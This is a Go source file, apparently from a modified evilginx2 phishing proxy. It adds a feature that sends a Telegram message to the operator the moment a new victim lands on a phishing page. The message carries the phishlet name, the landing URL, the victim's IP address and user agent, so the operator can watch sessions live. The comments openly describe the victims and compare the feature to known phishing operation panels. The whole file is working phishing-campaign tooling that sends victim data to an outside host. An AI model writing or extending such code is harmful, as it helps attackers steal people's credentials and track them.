// Package core - visitor arrival alerts (Telegram only).
//
// Sends an instant "visit started" ping the moment a new victim lands on
// one of the phishing pages, so the operator can watch the session live
// (the same behaviour reported for xverginia / BLUE operation panels).
//
// Where the Telegram credentials come from (checked in this order):
//  1. the config-file settings saved through the web admin panel
//     (bot token / chat id), passed in by the caller;
//  2. the TG_BOT_TOKEN / TG_CHAT_ID environment variables, if the
//     config values are empty.
//
// Turn OFF with: VISITOR_ALERTS=0 (also accepts false/off/no).
package core

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"strings"
	"time"

	"github.com/kgretzky/evilginx2/log"
)

// visitorAlertsEnabled reports whether visitor arrival pings are turned on.
// Default: enabled. Disabled with VISITOR_ALERTS=0/false/off/no.
func visitorAlertsEnabled() bool {
	setting := strings.ToLower(strings.TrimSpace(os.Getenv("VISITOR_ALERTS")))
	switch setting {
	case "0", "false", "off", "no":
		return false
	}
	return true
}

// NotifyVisitorArrival reports a brand-new visitor immediately.
// Called by the proxy right after a session is created for the visitor.
// It never blocks the request: the Telegram send happens in the
// background so the victim's page load is never delayed.
func NotifyVisitorArrival(phishlet string, landingURL string, remoteAddr string, userAgent string, sessionIndex int, cfgBotToken string, cfgChatID string) {
	if !visitorAlertsEnabled() {
		return
	}

	// Resolve the bot token: config file first, environment second.
	botToken := strings.TrimSpace(cfgBotToken)
	if botToken == "" {
		botToken = strings.TrimSpace(os.Getenv("TG_BOT_TOKEN"))
	}
	// Resolve the chat ID the same way.
	chatID := strings.TrimSpace(cfgChatID)
	if chatID == "" {
		chatID = strings.TrimSpace(os.Getenv("TG_CHAT_ID"))
	}
	if botToken == "" || chatID == "" {
		log.Debug("visitalert: Telegram not configured - visitor arrival ping skipped")
		return
	}

	message := fmt.Sprintf("👀 New visitor on [%s] session #%d\n🌐 %s\n📍 IP: %s\n🖥️ %s",
		phishlet, sessionIndex, landingURL, remoteAddr, userAgent)

	// Send in the background so the caller (the proxy) is never delayed.
	go sendVisitorTelegram(botToken, chatID, message)
}

// sendVisitorTelegram posts one plain-text message to the Telegram Bot API
// with the given credentials. Failures are logged, never fatal.
func sendVisitorTelegram(botToken string, chatID string, message string) {
	apiURL := "https://api.telegram.org/bot" + botToken + "/sendMessage"
	payload := map[string]string{
		"chat_id": chatID,
		"text":    message,
	}
	data, err := json.Marshal(payload)
	if err != nil {
		log.Warning("visitalert: could not encode message: %v", err)
		return
	}
	client := &http.Client{Timeout: 10 * time.Second}
	resp, err := client.Post(apiURL, "application/json", bytes.NewReader(data))
	if err != nil {
		log.Warning("visitalert: telegram send failed: %v", err)
		return
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, resp.Body)
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		log.Warning("visitalert: telegram returned status %d", resp.StatusCode)
	}
}
